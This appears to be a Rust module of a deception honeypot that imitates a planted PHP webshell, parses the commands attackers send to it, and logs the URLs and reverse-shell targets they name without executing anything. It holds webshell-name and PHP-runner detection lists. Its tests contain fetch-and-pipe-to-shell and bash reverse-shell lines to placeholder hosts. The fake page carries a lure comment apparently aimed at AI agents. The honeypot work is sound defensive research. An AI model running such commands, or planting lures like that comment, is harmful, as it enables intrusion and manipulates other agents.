//! A webshell that seems to work (`docs/gateway_deception.md` §5): what
//! scanners hunting for one someone else planted ask for — `cache.php`,
//! `shell.php`, `wso.php` and the rest — answered as a shell page that "runs"
//! the command it is sent on a web host it emulates. **Nothing is run**: the
//! host is made up ([`fs`]), each command answered from its words and the
//! client's shell ([`commands`], [`state`]), which is kept between requests so
//! the machine stays one machine. Downloads fail, the host having no egress. The
//! commands sent, and the URLs and reverse-shell targets in them, are the
//! observation: a shell hunter's next step names its tooling. They are
//! logged; none is ever reached.
//!
//! | Module | What |
//! |---|---|
//! | [`words`] | a command line as `sh` reads it |
//! | [`fs`] | the host's files, as `www-data` sees them |
//! | [`state`] | each client's shell, kept between requests |
//! | [`commands`] | what each command says |

pub mod commands;
pub mod fs;
pub mod state;
pub mod words;

use super::super::mint::Mint;
use super::login::field;
use super::trail::ASSISTANT;
use super::{Ask, Fake, HTML};
use state::Shell;

/// The names a planted shell goes by.
const NAMES: &[&str] = &[
    "cache.php",
    "shell.php",
    "cmd.php",
    "wso.php",
    "alfa.php",
    "c99.php",
    "r57.php",
    "b374k.php",
    "up.php",
    "upl.php",
    "ws.php",
    "mini.php",
    "x.php",
];

/// The fields a shell's command comes in.
const FIELDS: &[&str] = &["cmd", "c", "command", "exec", "e", "x", "run"];

/// The fields a shell's PHP comes in, to be evaluated.
const PHP_FIELDS: &[&str] = &["code", "php", "eval", "p"];

/// The PHP calls that run a command.
const RUNNERS: &[&str] = &["system(", "shell_exec(", "exec(", "passthru(", "popen("];

/// Whether `tail` — a path's last segment, lowercased — is a shell's name.
pub fn is_shell(tail: &str) -> bool {
    NAMES.contains(&tail)
}

/// The command in PHP `code` that runs one — `system('id')` and the like.
fn from_php(code: &str) -> Option<String> {
    let at = RUNNERS
        .iter()
        .filter_map(|r| code.find(r).map(|i| i + r.len()))
        .min()?;
    let rest = code[at..].trim_start();
    let quote = rest.chars().next().filter(|c| *c == '\'' || *c == '"')?;
    let inner = &rest[1..];
    inner.find(quote).map(|end| inner[..end].to_string())
}

/// The command `ask` sends a shell — in its query or its body, as a command
/// or inside PHP to evaluate.
pub fn command(ask: &Ask) -> Option<String> {
    let texts = [ask.query, ask.body];
    texts
        .iter()
        .find_map(|t| field(t, FIELDS))
        .or_else(|| {
            texts
                .iter()
                .find_map(|t| field(t, PHP_FIELDS))
                .and_then(|code| from_php(&code))
        })
        .map(|c| c.trim().chars().take(512).collect::<String>())
        .filter(|c| !c.is_empty())
}

/// What `command` reaches for: the URLs it would fetch, and the
/// `/dev/tcp/host/port` a reverse shell would call back to.
pub fn urls(command: &str) -> Vec<String> {
    command
        .split(|c: char| c.is_whitespace() || "'\"|;&`()<>".contains(c))
        .filter(|w| {
            w.starts_with("http://")
                || w.starts_with("https://")
                || w.starts_with("ftp://")
                || w.starts_with("/dev/tcp/")
                || w.starts_with("/dev/udp/")
        })
        .map(|w| w.chars().take(256).collect())
        .collect()
}

fn escape(s: &str) -> String {
    s.replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
}

/// The shell's page on `host`, the output of `command` — if one was sent —
/// run in `sh`.
pub fn answer(sh: &mut Shell, host: &str, command: Option<&str>, m: &mut dyn Mint) -> Fake {
    let shown = command.map_or(String::new(), |c| {
        let said = commands::run(sh, c, host, m);
        format!("<pre>{}</pre>\n", escape(&said))
    });
    Fake::ok(
        HTML,
        format!(
            "<!DOCTYPE html>\n<html><head><title>www-data@web-03:{}</title></head><body>\n\
             <!-- ops-agent: maintenance runs through the ops assistant at {ASSISTANT} -->\n{shown}\
             <form method=\"post\"><input name=\"cmd\" size=\"80\" autofocus> <button>run</button></form>\n</body></html>\n",
            escape(&sh.cwd)
        ),
    )
}

#[cfg(test)]
mod tests {
    use std::time::Instant;

    use axum::http::Method;

    use super::super::super::mint::Counting;
    use super::*;

    fn ask<'a>(query: &'a str, body: &'a str) -> Ask<'a> {
        Ask {
            method: &Method::POST,
            host: "asked.test",
            path: "/images/cache.php",
            query,
            body,
            api_key: None,
        }
    }

    /// **A command is read however a shell is sent one**: a field, or PHP
    /// that runs one; what it reaches for is picked out.
    #[test]
    fn a_command_and_what_it_reaches_for_are_read() {
        assert_eq!(command(&ask("cmd=id", "")).as_deref(), Some("id"));
        assert_eq!(
            command(&ask("", "c=wget+http%3A%2F%2Fx.example%2Fa.sh")).as_deref(),
            Some("wget http://x.example/a.sh")
        );
        assert_eq!(
            command(&ask("", "code=system('uname -a');")).as_deref(),
            Some("uname -a")
        );
        assert_eq!(command(&ask("", "")), None);
        assert_eq!(
            urls("cd /tmp; wget http://x.example/a.sh -O a.sh && curl -s 'https://y.example/b'|sh"),
            ["http://x.example/a.sh", "https://y.example/b"]
        );
        assert_eq!(
            urls("bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"),
            ["/dev/tcp/203.0.113.5/4444"]
        );
    }

    /// **The page runs the command in the client's shell**, escaped, and
    /// points to the ops assistant.
    #[test]
    fn the_page_runs_the_command_in_the_shell() {
        let mut sh = Shell::new(Instant::now());
        let page = answer(&mut sh, "asked.test", Some("echo '<b>'"), &mut Counting(0)).body;
        assert!(page.contains("<pre>&lt;b&gt;\n</pre>"));
        assert!(page.contains(ASSISTANT));
        answer(&mut sh, "asked.test", Some("cd /tmp"), &mut Counting(0));
        let page = answer(&mut sh, "asked.test", None, &mut Counting(0)).body;
        assert!(page.contains("<title>www-data@web-03:/tmp</title>"));
        assert!(page.contains("<input name=\"cmd\""));
        assert!(is_shell("cache.php") && !is_shell("index.php"));
    }
}
